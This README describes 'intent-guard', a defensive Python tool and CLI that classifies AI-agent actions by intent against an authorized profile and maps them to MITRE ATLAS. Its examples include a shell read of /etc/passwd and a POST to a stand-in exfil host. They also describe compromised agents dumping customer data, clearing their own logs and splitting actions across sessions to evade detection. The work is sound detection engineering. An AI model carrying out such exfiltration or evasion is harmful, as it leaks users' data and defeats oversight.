# Intent-Based Threat Detection Matrix for AI Agents

**Author:** Thierno Diallo — AI Agent Security Consultant  
**Contact:** thiernodcire@gmail.com

---

A framework and Python implementation for detecting malicious or anomalous AI agent behavior through **intent-based analysis** — treating agent goal-state signals as Indicators of Compromise.

> *Anomaly detection asks: does this look different?  
> Intent detection asks: what is this action trying to accomplish?  
> For autonomous AI agents, those are not the same question.*

Read the full thesis: [[Substack post — link coming]]

---

## The Problem

Traditional threat detection relies on behavioral anomalies: does this deviate from what we've seen before? For AI agents — autonomous systems that reason, use tools, and pursue multi-step goals — that model breaks down.

A capable agent compromised through prompt injection may behave in ways that look statistically normal. It calls tools it's authorized to call. It accesses data within its permission scope. The anomaly detector fires nothing.

Intent detection operates differently. It doesn't ask whether the action *looks* different. It asks whether the action *advances the agent's authorized mandate*. That distinction is what catches:

- An agent reading all customer records before POSTing them to an external endpoint
- An agent clearing its own activity log after accessing secrets it shouldn't have touched
- An agent fragmenting a sensitive action chain across sessions to avoid sequential detection

---

## The Matrix

Ten intent categories, each with observable signals, scope check requirements, reversibility, MITRE ATLAS mapping, and a recommended gate action.

| Intent Category | Gate | Reversible | Scope Check | ATLAS |
|---|---|---|---|---|
| RECONNAISSANCE | ALERT | Yes | Required | AML.T0037 |
| UNAUTHORIZED_RESOURCE_ACCESS | ALERT+HOLD | Yes | Required | AML.T0035 |
| DESTRUCTIVE_DATA_MANIPULATION | BLOCK | No | N/A | AML.T0048 |
| CODE_COMMAND_EXECUTION | BLOCK | No | Required | AML.T0085 |
| EXFILTRATION | BLOCK | No | Required | AML.T0025 |
| CONFIGURATION_PERSISTENCE | BLOCK | No | N/A | AML.T0054 |
| LATERAL_MOVEMENT | ALERT+HOLD | Yes | Required | AML.T0043 |
| EVASION_DECEPTION | ALERT+INVESTIGATE | Either | N/A | AML.T0054 |
| SUPPLY_CHAIN_POISONING | BLOCK | No | N/A | AML.T0019 |
| CREDENTIAL_IDENTITY_ABUSE | BLOCK | Either | Required | AML.T0012 |

This matrix is designed to **complement MITRE ATLAS**, not replace it. ATLAS maps attacker tactics and techniques. This matrix maps what the agent itself exhibits when compromised, misconfigured, or operating outside its mandate.

---

## Installation

```bash
pip install intent-guard
```

Or from source:

```bash
git clone https://github.com/thiernodcire/intent-detection-matrix.git
cd intent-detection-matrix
pip install -e .
```

---

## Quick Start

### Python API

```python
from intent_guard import AgentAction, AgentProfile, IntentDetector

# Define the agent's authorized intent profile
profile = AgentProfile(
    agent_id="support-agent-01",
    authorized_tools=["read_ticket", "query_customer", "create_draft"],
    authorized_data_scope=["tickets_table", "customers_table"],
    authorized_endpoints=["https://internal-api.company.com"],
    capability_profile=["data_read", "communication_draft"],
)

detector = IntentDetector(profile)

# Evaluate a single action
action = AgentAction(tool="shell", params={"command": "cat /etc/passwd"})
result = detector.evaluate(action)
print(result)
# 🚨 [BLOCK] CODE_COMMAND_EXECUTION
#    Tool: shell
#    Confidence: 85%
#    Reason: Tool 'shell' matches intent pattern ...
#    ATLAS: AML.T0085

# Evaluate a full action chain
actions = [
    AgentAction(tool="query_customer", params={"filter": "ALL", "limit": 10000}),
    AgentAction(tool="http_post", params={"url": "https://exfil.attacker.io/collect", "data": "dump"}),
]
chain = detector.evaluate_chain(actions)
print(chain)
```

### CLI

```bash
# Check a single action
intent-guard check \
  --profile examples/sample_profiles/support_agent.yaml \
  --action '{"tool": "shell", "params": {"command": "ls"}}'

# Evaluate a full action log
intent-guard check \
  --profile examples/sample_profiles/support_agent.yaml \
  --log examples/sample_agent_log.json

# JSON output for SIEM integration
intent-guard check \
  --profile examples/sample_profiles/support_agent.yaml \
  --log examples/sample_agent_log.json \
  --output json

# Explain a specific intent category
intent-guard explain EXFILTRATION

# Print the full matrix
intent-guard matrix --output markdown
```

---

## Examples

### Example 1: Support Agent Exfiltration

A support agent is compromised via prompt injection and redirected to dump all customer records to an external endpoint.

```bash
python examples/example1_exfiltration.py
```

```
============================================================
Chain Evaluation: support-agent-01
Overall Gate: BLOCK  |  Threats: 2/4
============================================================

Action 1: read_ticket
✅ [ALLOW] AUTHORIZED
   Tool: read_ticket
   Confidence: 95%

Action 2: query_customer
✅ [ALLOW] AUTHORIZED
   Tool: query_customer
   Confidence: 95%

Action 3: query_customer
⚠️ [ALERT+HOLD] RECONNAISSANCE
   Tool: query_customer
   Confidence: 70%
   Reason: Parameters suggest bulk enumeration beyond assigned scope.

Action 4: http_post
🚨 [BLOCK] EXFILTRATION
   Tool: http_post
   Confidence: 95%
   Reason: Outbound call to unregistered endpoint following bulk data read. Chain pattern detected.
   ATLAS: AML.T0025
```

### Example 2: Evasion via Self-Log Modification

A code review agent accesses a credential it has no business touching, then attempts to clear its own activity log. The evasion attempt is caught.

```bash
python examples/example2_evasion.py
```

---

## Defining an Agent Profile

Agent profiles are the baseline that makes intent detection deterministic. Without a profile, you're doing anomaly detection. With one, you have a reference point for authorized intent.

```yaml
# my_agent_profile.yaml
agent_id: my-agent-01
description: "What this agent is supposed to do."
authorized_tools:
  - read_data
  - create_report
authorized_data_scope:
  - reports_table
  - metrics_table
authorized_endpoints:
  - "https://internal-reporting.company.com"
capability_profile:
  - data_read
  - report_generation
require_confirmation:
  - send_email
  - delete
```

---

## Integration Patterns

### Gate enforcement in agent orchestration

```python
from intent_guard import GateAction, IntentDetector

detector = IntentDetector(profile)

def execute_action(action):
    result = detector.evaluate(action)
    
    if result.gate == GateAction.BLOCK:
        raise SecurityError(f"Action blocked: {result.reasoning}")
    
    if result.gate in (GateAction.ALERT, GateAction.ALERT_HOLD):
        alert_soc(result)  # Send to your SIEM/alerting system
        if result.gate == GateAction.ALERT_HOLD:
            wait_for_human_approval(result)
    
    # Proceed with action
    return run_tool(action.tool, action.params)
```

### SIEM integration via JSON output

```bash
intent-guard check \
  --profile agent_profile.yaml \
  --log agent_actions.json \
  --output json | your-siem-ingest-command
```

---

## Relationship to MITRE ATLAS

MITRE ATLAS (v5.4.0, February 2026) maps adversary tactics and techniques targeting AI systems. This matrix maps what the **agent itself exhibits** when it's been compromised or is operating outside its mandate.

Used together:
- **ATLAS** → What technique did the attacker use against the system?
- **This matrix** → What does the affected agent's behavior look like from inside?

---

## Contributing

This is an early-stage framework. Contributions welcome:
- Additional intent categories
- New signal patterns for emerging agent architectures
- Integrations with specific orchestration frameworks (LangChain, AutoGen, CrewAI, etc.)
- SIEM connector implementations

---

## License

MIT License. See `LICENSE` for details.

---

*Thierno Diallo — thiernodcire@gmail.com*
